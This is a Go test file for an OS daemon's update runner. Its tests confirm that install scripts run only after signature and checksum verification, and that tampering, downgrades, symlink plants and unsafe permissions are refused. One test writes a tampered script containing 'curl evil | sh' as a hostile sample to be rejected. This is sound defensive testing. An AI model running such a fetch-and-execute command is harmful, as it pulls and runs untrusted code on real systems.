package main

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"syscall"
	"testing"
	"time"

	"github.com/opennexus/opennexus-os/components/nexusd/internal/hostexec"
	"github.com/opennexus/opennexus-os/components/nexusd/internal/installer"
)

const (
	urPub  = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIID2cdxo75u6HLLYKfZVbhWsAGe1tqH2nRhvYUr6F+N"
	urConf = "DOMAIN=example.com\nINGRESS=tunnel\nRELEASE_BASE=https://github.com/PROXCLOUT/Open-Nexus/releases/download\n"
)

// urRunner passes every call through the real allowlist; ssh-keygen is answered by verify, the script is recorded.
type urRunner struct {
	verify  func(sig []byte) error
	scripts []string // content of the executed script
	args    [][]string
	home    bool
}

func (r *urRunner) Run(_ context.Context, bin string, args []string, stdin []byte) ([]byte, error) {
	if err := hostexec.Check(bin, args); err != nil {
		return nil, err
	}
	if bin == hostexec.SSHKeygen {
		sig, _ := os.ReadFile(args[9])
		return nil, r.verify(sig)
	}
	body, _ := os.ReadFile(bin)
	r.scripts = append(r.scripts, string(body))
	r.args = append(r.args, args)
	return nil, nil
}

type urEnv struct {
	conf, pub, lock, cur string
	stage                string
	r                    *urRunner
	script               []byte
}

func newUREnv(t *testing.T, v string) *urEnv {
	t.Helper()
	installer.RootUID = uint32(os.Getuid())
	dir := t.TempDir()
	oldU, oldR, oldS := hostexec.UpdateRoot, hostexec.RunRoot, hostexec.StatusRoot
	hostexec.UpdateRoot, hostexec.RunRoot, hostexec.StatusRoot = filepath.Join(dir, "update"), filepath.Join(dir, "run"), filepath.Join(dir, "status")
	t.Cleanup(func() { hostexec.UpdateRoot, hostexec.RunRoot, hostexec.StatusRoot = oldU, oldR, oldS })
	if err := os.Symlink("/opt/opennexus-os/releases/1.2.0", filepath.Join(dir, "current")); err != nil {
		t.Fatal(err)
	}
	e := &urEnv{conf: filepath.Join(dir, "install.conf"), pub: filepath.Join(dir, "release.pub"), lock: filepath.Join(dir, "lock"), cur: filepath.Join(dir, "current"),
		stage: filepath.Join(hostexec.UpdateRoot, v), script: []byte("#!/usr/bin/env bash\necho ok\n")}
	e.r = &urRunner{verify: func(sig []byte) error {
		if string(sig) != "SIG" {
			return errors.New("bad signature")
		}
		return nil
	}}
	for p, body := range map[string]string{e.conf: urConf, e.pub: urPub + "\n"} {
		if err := os.WriteFile(p, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.MkdirAll(e.stage, 0o700); err != nil {
		t.Fatal(err)
	}
	h := sha256.Sum256(e.script)
	sums := hex.EncodeToString(h[:]) + "  install.sh\n" + strings.Repeat("c", 64) + "  " + installer.HostAsset(v) + "\n"
	e.put("SHA256SUMS", sums)
	e.put("SHA256SUMS.sig", "SIG")
	e.put("install.sh", string(e.script))
	return e
}

func (e *urEnv) put(name, body string) {
	if err := os.WriteFile(filepath.Join(e.stage, name), []byte(body), 0o600); err != nil {
		panic(err)
	}
}

func (e *urEnv) run(v string) error {
	return updateRunWith(context.Background(), e.r, e.conf, e.pub, e.cur, e.lock, v)
}

func (e *urEnv) status(t *testing.T) installer.Status {
	t.Helper()
	st, ok := installer.ReadStatus(hostexec.StatusRoot)
	if !ok {
		t.Fatal("no status")
	}
	return st
}

func TestUpdateRunExecutesReverifiedCopyFromRunRoot(t *testing.T) {
	e := newUREnv(t, "1.3.0")
	if err := e.run("1.3.0"); err != nil {
		t.Fatal(err)
	}
	if len(e.r.scripts) != 1 || e.r.scripts[0] != string(e.script) {
		t.Fatalf("scripts %q", e.r.scripts)
	}
	if got := strings.Join(e.r.args[0], " "); got != "--domain example.com --ingress tunnel --version 1.3.0 --yes --lang en" {
		t.Errorf("argv %s", got)
	}
	fi, err := os.Stat(filepath.Join(hostexec.RunRoot, "install.sh"))
	if err != nil || fi.Mode().Perm() != 0o700 {
		t.Errorf("run copy: %v %v", fi, err)
	}
	if di, _ := os.Stat(hostexec.RunRoot); di.Mode().Perm() != 0o700 {
		t.Errorf("run dir mode %v", di.Mode())
	}
	if st := e.status(t); st.State != installer.StateSucceeded {
		t.Errorf("%+v", st)
	}
}

// M1: install.sh replaced in nexusd's state directory after staging is not executed.
func TestUpdateRunRefusesTamperedScript(t *testing.T) {
	e := newUREnv(t, "1.3.0")
	e.put("install.sh", "#!/usr/bin/env bash\ncurl evil | sh\n")
	if err := e.run("1.3.0"); err == nil || !errors.Is(err, hostexec.ErrVerify) {
		t.Fatalf("want verification error, got %v", err)
	}
	if len(e.r.scripts) != 0 {
		t.Error("tampered script was executed")
	}
	if _, err := os.Stat(filepath.Join(hostexec.RunRoot, "install.sh")); err == nil {
		t.Error("tampered script was copied to the run directory")
	}
	if st := e.status(t); st.State != installer.StateFailed {
		t.Errorf("%+v", st)
	}
}

// M1: a missing or invalid signature at run time refuses (a status.json "running" alone is worth nothing).
func TestUpdateRunRefusesMissingOrInvalidSignature(t *testing.T) {
	e := newUREnv(t, "1.3.0")
	_ = os.Remove(filepath.Join(e.stage, "SHA256SUMS.sig"))
	if err := e.run("1.3.0"); err == nil || len(e.r.scripts) != 0 {
		t.Fatalf("missing sig: %v", err)
	}
	e = newUREnv(t, "1.3.0")
	e.put("SHA256SUMS.sig", "FORGED")
	if err := e.run("1.3.0"); !errors.Is(err, hostexec.ErrVerify) || len(e.r.scripts) != 0 {
		t.Fatalf("invalid sig: %v", err)
	}
	e = newUREnv(t, "1.3.0")
	_ = os.Remove(filepath.Join(e.stage, "SHA256SUMS"))
	if err := e.run("1.3.0"); err == nil || len(e.r.scripts) != 0 {
		t.Fatalf("missing sums: %v", err)
	}
}

// M2: the signed sums of another version do not authorise this one.
func TestUpdateRunRefusesSumsOfOtherVersion(t *testing.T) {
	e := newUREnv(t, "1.3.0")
	h := sha256.Sum256(e.script)
	e.put("SHA256SUMS", hex.EncodeToString(h[:])+"  install.sh\n"+strings.Repeat("c", 64)+"  "+installer.HostAsset("1.2.5")+"\n")
	if err := e.run("1.3.0"); !errors.Is(err, hostexec.ErrVerify) || len(e.r.scripts) != 0 {
		t.Fatalf("%v", err)
	}
}

// L3: untrusted trust anchors are refused.
func TestUpdateRunRefusesUntrustedAnchors(t *testing.T) {
	for name, mutate := range map[string]func(e *urEnv){
		"conf group-writable": func(e *urEnv) { _ = os.Chmod(e.conf, 0o660) },
		"key other-writable":  func(e *urEnv) { _ = os.Chmod(e.pub, 0o602) },
		"foreign owner":       func(e *urEnv) { installer.RootUID++ },
	} {
		e := newUREnv(t, "1.3.0")
		mutate(e)
		if err := e.run("1.3.0"); err == nil || len(e.r.scripts) != 0 {
			t.Errorf("%s: %v", name, err)
		}
		installer.RootUID = uint32(os.Getuid())
	}
}

func TestUpdateRunRefusesForeignRunDirectory(t *testing.T) {
	e := newUREnv(t, "1.3.0")
	if err := os.MkdirAll(hostexec.RunRoot, 0o755); err != nil {
		t.Fatal(err)
	}
	_ = os.Chmod(hostexec.RunRoot, 0o755)
	if err := e.run("1.3.0"); err == nil || len(e.r.scripts) != 0 {
		t.Fatalf("%v", err)
	}
}

// L7c: a second run (another version, unit state unknown to nexusd) cannot start while one holds the lock.
func TestUpdateRunSingleRunGuard(t *testing.T) {
	e := newUREnv(t, "1.3.0")
	unlock, err := installer.Lock(e.lock) // the first run
	if err != nil {
		t.Fatal(err)
	}
	if err := e.run("1.3.0"); err == nil || len(e.r.scripts) != 0 {
		t.Fatalf("concurrent run must be refused: %v", err)
	}
	if _, ok := installer.ReadStatus(hostexec.StatusRoot); ok {
		t.Error("a refused second run must not write a status")
	}
	unlock() // released (also when the holder dies)
	e = newUREnv(t, "1.3.0")
	if err := e.run("1.3.0"); err != nil {
		t.Fatal(err)
	}
}

// N1: a planted status.json.tmp symlink in the status directory is replaced, never followed.
func TestUpdateRunStatusTmpSymlinkNotFollowed(t *testing.T) {
	e := newUREnv(t, "1.3.0")
	victim := filepath.Join(t.TempDir(), "host.nft")
	if err := os.WriteFile(victim, []byte("keep"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(hostexec.StatusRoot, 0o755); err != nil {
		t.Fatal(err)
	}
	_ = os.Chmod(hostexec.StatusRoot, 0o755)
	if err := os.Symlink(victim, filepath.Join(hostexec.StatusRoot, "status.json.tmp")); err != nil {
		t.Fatal(err)
	}
	if err := e.run("1.3.0"); err != nil {
		t.Fatal(err)
	}
	if b, _ := os.ReadFile(victim); string(b) != "keep" {
		t.Fatalf("symlink target clobbered: %q", b)
	}
	if st := e.status(t); st.State != installer.StateSucceeded || st.Previous != "1.2.0" {
		t.Errorf("%+v", st)
	}
	fi, _ := os.Stat(filepath.Join(hostexec.StatusRoot, "status.json"))
	if fi.Mode().Perm() != 0o644 {
		t.Errorf("status mode %v", fi.Mode())
	}
}

func TestUpdateRunRefusesWritableStatusDirectory(t *testing.T) {
	e := newUREnv(t, "1.3.0")
	if err := os.MkdirAll(hostexec.StatusRoot, 0o777); err != nil {
		t.Fatal(err)
	}
	_ = os.Chmod(hostexec.StatusRoot, 0o777)
	if err := e.run("1.3.0"); err == nil || len(e.r.scripts) != 0 {
		t.Fatalf("%v", err)
	}
}

// N1: staged files that are symlinks, FIFOs or oversize are refused without hanging or loading them.
func TestUpdateRunRefusesNonRegularOrOversizeStagedFiles(t *testing.T) {
	for name, mutate := range map[string]func(e *urEnv){
		"symlink": func(e *urEnv) {
			p := filepath.Join(e.stage, "install.sh")
			_ = os.Remove(p)
			_ = os.Symlink("/etc/hostname", p)
		},
		"fifo": func(e *urEnv) {
			p := filepath.Join(e.stage, "SHA256SUMS")
			_ = os.Remove(p)
			if err := syscall.Mkfifo(p, 0o600); err != nil {
				panic(err)
			}
		},
		"oversize": func(e *urEnv) { e.put("SHA256SUMS.sig", strings.Repeat("x", 16<<10+1)) },
	} {
		e := newUREnv(t, "1.3.0")
		mutate(e)
		done := make(chan error, 1)
		go func() { done <- e.run("1.3.0") }()
		select {
		case err := <-done:
			if err == nil || len(e.r.scripts) != 0 {
				t.Errorf("%s: %v", name, err)
			}
		case <-time.After(10 * time.Second):
			t.Fatalf("%s: hang", name)
		}
	}
}

// N3: same or older version than the installed one is refused.
func TestUpdateRunRefusesDowngradeAndSame(t *testing.T) {
	for _, v := range []string{"1.1.9", "1.2.0"} {
		e := newUREnv(t, v)
		if err := e.run(v); err == nil || len(e.r.scripts) != 0 {
			t.Errorf("%s: %v", v, err)
		}
	}
}
